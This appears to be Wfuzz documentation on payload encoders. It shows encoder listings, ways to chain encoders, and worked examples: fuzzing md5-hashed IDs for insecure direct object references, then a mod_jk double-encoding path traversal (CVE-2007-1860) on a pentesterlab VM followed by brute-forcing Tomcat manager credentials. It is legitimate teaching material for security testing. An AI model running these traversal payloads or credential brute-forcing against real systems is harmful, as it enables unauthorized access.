In Wfuzz, a encoder is a transformation of a payload from one format to another. A list of the available encoders can be obtained using the following command:

````
$ python wfuzz.py -e encoders

Available encoders:

  Category      | Name              | Description                                                                       
---------------------------------------------------------------------------------------------------------
  url           | utf8_binary       | Replaces ALL characters in string using the \uxx escape                           
  url           | first_nibble_hex  | Replaces ALL characters in string using the %%dd? escape                          
  hashes        | base64            | Encodes the given string using base64                                             
  hashes        | md5               | Applies a md5 hash to the given string                                            
  db            | mysql_char        | Converts ALL characters to MySQL's char(xx)                                       
  url_safe, url | urlencode         | Replace special characters in string using the %xx escape. Letters, digits, and   
                |                   | the characters '_.-' are never quoted.                                            
  db            | mssql_char        | Converts ALL characters to MsSQL's char(xx)                                       
  html          | html_decimal      | Replaces ALL characters in string using the &#dd; escape                          
  url           | doble_nibble_hex  | Replaces ALL characters in string using the %%dd%dd escape                        
  url_safe, url | double urlencode  | Applies a double encode to special characters in string using the %25xx escape.   
                |                   | Letters, digits, and the characters '_.-' are never quoted.                       
  url           | second_nibble_hex | Replaces ALL characters in string using the %?%dd escape                          
  url           | uri_unicode       | Replaces ALL characters in string using the %u00xx escape                         
  default       | random_upper      | Replaces random characters in string with its capitals letters                    
  url           | uri_double_hex    | Encodes ALL charachers using the %25xx escape.                                    
  html          | html_hexadecimal  | Replaces ALL characters in string using the &#xx; escape                          
  url           | utf8              | Replaces ALL characters in string using the \u00xx escape                         
  hashes        | sha1              | Applies a sha1 hash to the given string                                           
  html          | html_escape       | Convert the characters '&', '<' and '>' in string to HTML-safe sequences.         
  url           | uri_triple_hex    | Encodes ALL charachers using the %25%xx%xx escape.                                
  default       | none              | Returns string without changes                                                    
  default       | hexlify           | Every byte of data is converted into the corresponding 2-digit hex representatio  
                |                   | n.                                                                                
  url           | uri_hex           | Encodes ALL charachers using the %xx escape.                                      
  db            | oracle_char       | Converts ALL characters to Oracle's chr(xx)      
````

## Combining encoders

Encoders are specified in the payload, just after the parameters, for example:

````
wfuzz.py -z file,dic.txt,md5 http://vulnweb.com/FUZZ
````

Several encoders can be specified at once, using "-" as a separator:

````
$ python wfuzz.py -z list,1-2-3,md5-sha1-none http://webscantest.com/FUZZ
********************************************************
* Wfuzz 2.2 - The Web Bruteforcer                      *
********************************************************

Target: http://webscantest.com/FUZZ
Total requests: 9

==================================================================
ID      Response   Lines      Word         Chars          Request    
==================================================================

00000:  C=200     38 L       121 W         1486 Ch        "da4b9237bacccdf19c0760cab7aec4a8359010b0"
00001:  C=200     38 L       121 W         1486 Ch        "c4ca4238a0b923820dcc509a6f75849b"
00002:  C=200     38 L       121 W         1486 Ch        "3"
00003:  C=200     38 L       121 W         1486 Ch        "77de68daecd823babbb58edb1c8e14d7106e83bb"
00004:  C=200     38 L       121 W         1486 Ch        "1"
00005:  C=200     38 L       121 W         1486 Ch        "356a192b7913b04c54574d18c28d46e6395428ab"
00006:  C=200     38 L       121 W         1486 Ch        "eccbc87e4b5ce2fe28308fd9f2a7baf3"
00007:  C=200     38 L       121 W         1486 Ch        "2"
00008:  C=200     38 L       121 W         1486 Ch        "c81e728d9d4c2f636f067f89cc14862c"

Total time: 0.428943
Processed Requests: 9
Filtered Requests: 0
Requests/sec.: 20.98180
````

Encoders can also be chained using the "@" char:

````
$ python wfuzz.py -z list,1-2-3,sha1-sha1@none http://webscantest.com/FUZZ
********************************************************
* Wfuzz 2.2 - The Web Bruteforcer                      *
********************************************************

Target: http://webscantest.com/FUZZ
Total requests: 6

==================================================================
ID      Response   Lines      Word         Chars          Request    
==================================================================

00000:  C=200     38 L       121 W         1486 Ch        "356a192b7913b04c54574d18c28d46e6395428ab"
00001:  C=200     38 L       121 W         1486 Ch        "356a192b7913b04c54574d18c28d46e6395428ab"
00002:  C=200     38 L       121 W         1486 Ch        "77de68daecd823babbb58edb1c8e14d7106e83bb"
00003:  C=200     38 L       121 W         1486 Ch        "da4b9237bacccdf19c0760cab7aec4a8359010b0"
00004:  C=200     38 L       121 W         1486 Ch        "da4b9237bacccdf19c0760cab7aec4a8359010b0"
00005:  C=200     38 L       121 W         1486 Ch        "77de68daecd823babbb58edb1c8e14d7106e83bb"
````

They can also be selected by category, for example:

````
$ python wfuzz.py -z list,1-2-3,hashes http://webscantest.com/FUZZ
********************************************************
* Wfuzz 2.1 - The Web Bruteforcer                      *
********************************************************

Target: http://webscantest.com/FUZZ
Total requests: 9

==================================================================
ID      Response   Lines      Word         Chars          Request    
==================================================================

00000:  C=200     38 L       121 W         1486 Ch        "Mw=="
00001:  C=200     38 L       121 W         1486 Ch        "c81e728d9d4c2f636f067f89cc14862c"
00002:  C=200     38 L       121 W         1486 Ch        "77de68daecd823babbb58edb1c8e14d7106e83bb"
00003:  C=200     38 L       121 W         1486 Ch        "da4b9237bacccdf19c0760cab7aec4a8359010b0"
00004:  C=200     38 L       121 W         1486 Ch        "c4ca4238a0b923820dcc509a6f75849b"
00005:  C=200     38 L       121 W         1486 Ch        "356a192b7913b04c54574d18c28d46e6395428ab"
00006:  C=200     38 L       121 W         1486 Ch        "MQ=="
00007:  C=200     38 L       121 W         1486 Ch        "Mg=="
00008:  C=200     38 L       121 W         1486 Ch        "eccbc87e4b5ce2fe28308fd9f2a7baf3"

Total time: 0.400960
Processed Requests: 9
Filtered Requests: 0
Requests/sec.: 22.44607
````


## Testing for Insecure Direct Object References

A typical example where you could use encoders, is when looking for insecure direct object references, where the identifier is a numeric hash. Quoting the Owasp guide [1] "Insecure Direct Object References occur when an application provides direct access to objects based on user-supplied input. As a result of this vulnerability attackers can bypass authorization and access resources in the system directly, for example database records or files."

For example, in the following website the id is used as an index to obtain different content:

- http://www.philotek.com/page.php?id=c4ca4238a0b923820dcc509a6f75849b

Taking a closer look to the id value, is easy to identify the md5 value of the number 1.

````
$ echo -n 1 | md5sum
c4ca4238a0b923820dcc509a6f75849b
````

Using the previous information, you can use Wfuzz to find valid pages:

````
   $ python wfuzz.py -z range,0-5,md5 --hh 8381 http://www.philotek.com/page.php?id=FUZZ
   ********************************************************
   * Wfuzz 2.1.3 - The Web Bruteforcer                      *
   ********************************************************
   
   Target: http://www.philotek.com/page.php?id=FUZZ
   Total requests: 6
   
   ==================================================================
   ID      Response   Lines      Word         Chars          Request    
   ==================================================================
   
   00000:  C=200    304 L       757 W         9987 Ch        "a87ff679a2f3e71d9181a67b7542122c"
   00002:  C=200    310 L       903 W        11705 Ch        "eccbc87e4b5ce2fe28308fd9f2a7baf3"
   00003:  C=200    303 L       784 W        10339 Ch        "e4da3b7fbbce2345d7772b0674a318d5"
   00004:  C=200    301 L       724 W         9824 Ch        "c4ca4238a0b923820dcc509a6f75849b"
   00005:  C=200    315 L      1365 W        14147 Ch        "c81e728d9d4c2f636f067f89cc14862c"
   
   Total time: 0.509788
   Processed Requests: 6
   Filtered Requests: 1
   Requests/sec.: 11.76959
````

## Exploiting double encoding issues

A more interesting example exploiting encoding issues in web servers is described below.

From the Apache documentation [4] "A Tomcat worker is a Tomcat instance that is waiting to execute servlets on behalf of some web server. For example, we can have a web server such as Apache forwarding servlet requests to a Tomcat process (the worker) running behind it."

This scenario, when using a vulnerable version of mod_jk, is prone to double encoding issues. From the CVE-2007-1860 [5]: "mod_jk in Apache Tomcat JK Web Server Connector 1.2.x before 1.2.23 decodes request URLs within the Apache HTTP Server before passing the URL to Tomcat, which allows remote attackers to access protected pages via a crafted prefix JkMount, possibly involving double-encoded .. (dot dot) sequences and directory traversal, a related issue to CVE-2007-0450."

A good explanation of the vulnerability, in Spanish, from my former colleague Abel can be found at [3].

While looking for an example of this scenario on the Internet, I stumbled upon this pentesterlab.com's exercise with a detailed walk through on how to exploit this issue [2]. They are kindly supplying a vulnerable virtual machine for the exercise, which is the one used for the example below.

We are skipping some steps for the sake of brevity, I recommend to read the full pentesterlab exercise for a detailed explanation.

Firstly, we are going to look directly for Tomcat content using the following:

````
$ python wfuzz.py -w tomcat.txt --hc 404 http://192.168.0.15/FUZZ
********************************************************
* Wfuzz 2.1.3 - The Web Bruteforcer                      *
********************************************************

Target: http://192.168.0.15/FUZZ
Total requests: 62

==================================================================
ID      Response   Lines      Word         Chars          Request    
==================================================================

00000:  C=200    121 L       548 W         5222 Ch        "examples/servlets/index.html"
00004:  C=500     15 L        86 W         2185 Ch        "examples/jsp/source.jsp"
00005:  C=200     57 L       204 W         1451 Ch        "examples/jsp/snp/snoop.jsp"
00026:  C=200    370 L      1178 W        16288 Ch        "examples/jsp/index.html"

Total time: 0.272580
Processed Requests: 62
Filtered Requests: 58
Requests/sec.: 227.4554
````

Unfortunately, the Tomcat's manager console seems not to be available. However, and going directly to the point, we know that there is a mod_jk vulnerable to a double-encoded path traversal, which can be easily exploited using Wfuzz url's encoder category (you can select encoders by name and also using a category group).

````
$ python wfuzz.py -z list,../..,url -w tomcat.txt --sc 401 http://192.168.0.15/examples/servlets/FUZZ/FUZ2Z
********************************************************
* Wfuzz 2.1.3 - The Web Bruteforcer                      *
********************************************************

Target: http://192.168.0.15/examples/servlets/FUZZ/FUZ2Z
Total requests: 682

==================================================================
ID      Response   Lines      Word         Chars          Request    
==================================================================

00411:  C=401     66 L       300 W         2573 Ch        "%252e%252e/%252e%252e - manager/html"
00436:  C=401     66 L       300 W         2573 Ch        "%252e%252e/%252e%252e - manager/jmxproxy"
00443:  C=401     66 L       300 W         2573 Ch        "%252e%252e/%252e%252e - manager/list"
00444:  C=401     66 L       300 W         2573 Ch        "%252e%252e/%252e%252e - manager/html/deploy?deployPath=&deployConfig=&deployWar="
00448:  C=401     66 L       300 W         2573 Ch        "%252e%252e/%252e%252e - manager/status"
00525:  C=401     66 L       300 W         2573 Ch        "%25%32%65%25%32%65/%25%32%65%25%32%65 - manager/html"
00563:  C=401     66 L       300 W         2573 Ch        "%25%32%65%25%32%65/%25%32%65%25%32%65 - manager/status"
00570:  C=401     66 L       300 W         2573 Ch        "%25%32%65%25%32%65/%25%32%65%25%32%65 - manager/list"
00571:  C=401     66 L       300 W         2573 Ch        "%25%32%65%25%32%65/%25%32%65%25%32%65 - manager/jmxproxy"
00573:  C=401     66 L       300 W         2573 Ch        "%25%32%65%25%32%65/%25%32%65%25%32%65 - manager/html/deploy?deployPath=&deployConfig=&deployWar="

Total time: 1.282586
Processed Requests: 682
Filtered Requests: 672
Requests/sec.: 531.7381
````

Now we are reaching the Tomcat's administration panel behind the Apache front-end,and for completeness we can check for default credentials:

````
$ python wfuzz.py -z list,../..,uri_double_hex -w tomcat_pass.txt --basic admin:FUZ2Z --hc 401 http://192.168.0.15/examples/servlets/FUZZ/manager/html
********************************************************
* Wfuzz 2.1.3 - The Web Bruteforcer                      *
********************************************************

Target: http://192.168.0.15/examples/servlets/FUZZ/manager/html
Total requests: 12

==================================================================
ID      Response   Lines      Word         Chars          Request    
==================================================================

00006:  C=200    346 L       785 W        14132 Ch        "%252e%252e/%252e%252e - "

Total time: 0.105841
Processed Requests: 12
Filtered Requests: 11
Requests/sec.: 113.3766
````

References:

* [1] https://www.owasp.org/index.php/Testing_for_Insecure_Direct_Object_References_%28OTG-AUTHZ-004%29
* [2] https://pentesterlab.com/exercises/cve-2007-1860/course
* [3] http://blog.s21sec.com/2010/04/peligros-del-doble-encoding-en-http.html
* [4] http://tomcat.apache.org/connectors-doc/generic_howto/workers.html
* [5] http://cve.mitre.org/cgi-bin/cvename.cgi?name=CVE-2007-1860